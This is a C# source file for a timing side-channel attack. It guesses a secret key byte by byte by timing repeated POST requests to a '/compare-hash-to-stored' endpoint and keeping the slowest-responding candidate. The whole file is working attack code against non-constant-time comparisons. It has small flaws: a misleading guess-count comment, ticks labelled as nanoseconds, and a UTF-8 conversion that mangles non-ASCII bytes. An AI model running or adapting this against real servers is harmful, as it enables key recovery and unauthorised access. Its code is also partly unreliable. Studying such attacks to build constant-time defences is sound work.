using System.Diagnostics;
using System.Text;
using System.Text.Json;

namespace Attacks
{
    public class TimingAttack
    {
        private readonly HttpClient _http;

        public TimingAttack(string baseAddress)
        {
            _http = new HttpClient { BaseAddress = new Uri(baseAddress) };
        }

        public byte[] GuessKey(int keyLength)
        {
            var guess = new byte[keyLength];

            for (int position = 0; position < keyLength; position++)
            {
                long bestTime = long.MinValue;
                byte bestByte = 0;

                for (int candidate = 0; candidate <= 255; candidate++)
                {
                    guess[position] = (byte)candidate;

                    // Send many probes and average — network jitter is noisy
                    long avgNs = MeasureAverageResponseTime(guess, probes: 1000);

                    if (avgNs > bestTime)
                    {
                        bestTime = avgNs;
                        bestByte = (byte)candidate;
                    }
                }

                guess[position] = bestByte; // Lock in the winner, move to next byte
            }

            return guess; // Full key recovered in 256 × keyLength guesses
        }

        private long MeasureAverageResponseTime(byte[] guess, int probes)
        {
            long total = 0;

            for (int i = 0; i < probes; i++)
            {
                var sw = Stopwatch.StartNew();
                SendRequestToServer(guess);
                sw.Stop();
                total += sw.ElapsedTicks;
            }

            return total / probes;
        }

        private bool SendRequestToServer(byte[] guess)
        {
            string guessStr = Encoding.UTF8.GetString(guess);
            string json = JsonSerializer.Serialize(guessStr);
            using var content = new StringContent(json, Encoding.UTF8, "application/json");
            using var response = _http.PostAsync("/compare-hash-to-stored", content).GetAwaiter().GetResult();
            string body = response.Content.ReadAsStringAsync().GetAwaiter().GetResult();
            return JsonSerializer.Deserialize<bool>(body);
        }
    }
}
